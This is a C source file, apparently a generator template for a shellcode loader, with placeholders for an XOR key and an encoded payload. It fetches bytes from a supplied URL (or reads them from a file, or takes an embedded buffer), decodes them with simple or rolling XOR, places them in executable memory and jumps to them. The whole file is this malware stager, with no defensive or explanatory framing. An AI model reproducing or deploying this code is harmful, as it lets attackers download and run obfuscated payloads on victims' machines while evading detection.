#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include "curl_util.h"

void decode(void *buf, size_t size) {
    #ifdef ENCODING_XOR
    int key = {KEY};
    for (size_t i = 0; i < size; i++) {
        ((char *)buf)[i] ^= key;
    }
    #endif
}

void decode_rolling_xor(void * buf, size_t size, unsigned char initial_key) {
    #ifdef ENCODING_ROLLING_XOR
    unsigned char current_key = initial_key;
    
    for (unsigned int i = 0; i < size; i++) {
        unsigned char encrypted_byte = ((unsigned char *)buf)[i];
        unsigned char positional_key = (current_key + i) % 256;

        ((unsigned char *)buf)[i] = encrypted_byte ^ positional_key;
        
        current_key = encrypted_byte;
    }
    #endif
}

void run_curl(char *url) {

    struct MemoryStruct chunk;
    curl_load_memory(url, &chunk);
    void *exec_mem = mmap(NULL, chunk.size, PROT_READ|PROT_WRITE|PROT_EXEC,
                      MAP_ANON|MAP_PRIVATE, -1, 0);
    memcpy(exec_mem, chunk.memory, chunk.size);
    decode(exec_mem, chunk.size);
    int (*func)() = (int(*)())exec_mem;
    func();
    curl_cleanup(&chunk);
    munmap(exec_mem, chunk.size);
}

void run_file(char * filename) {
    FILE * file = fopen(filename, "rb");
    if (!file) {
        perror("fopen");
        return; 
    }
    fseek(file, 0, SEEK_END);
    size_t size = ftell(file);
    fseek(file, 0, SEEK_SET);
    void *exec_mem = mmap(NULL, size, PROT_READ|PROT_WRITE|PROT_EXEC,
                          MAP_ANON|MAP_PRIVATE, -1, 0);
    if (fread(exec_mem, 1, size, file) != size) {
        perror("fread");
        fclose(file);
        munmap(exec_mem, size);
        return;
    }
    decode(exec_mem, size);
    fclose(file); 
    int (*func)() = (int(*)())exec_mem;
    func();
    munmap(exec_mem, size);
}

void run_encoded_buffer() {    
    {payload}
    decode_rolling_xor(payload, payload_len, initial_key);
    int (*func)() = (int(*)())payload;
    func();

}

int main (int argc, char *argv[])
{
    if (argc < 2) {
        run_encoded_buffer();
    }
    else if (strstr(argv[1], "http")) {
        int index = strstr(argv[1], "http") - argv[1];
        if (index ==0) {
            run_curl(argv[1]);  
        }
        else {
            printf("Invalid URL\n");
            return 1;
        }
    }
    else {
        run_file(argv[1]);
    }
    return 0;
}

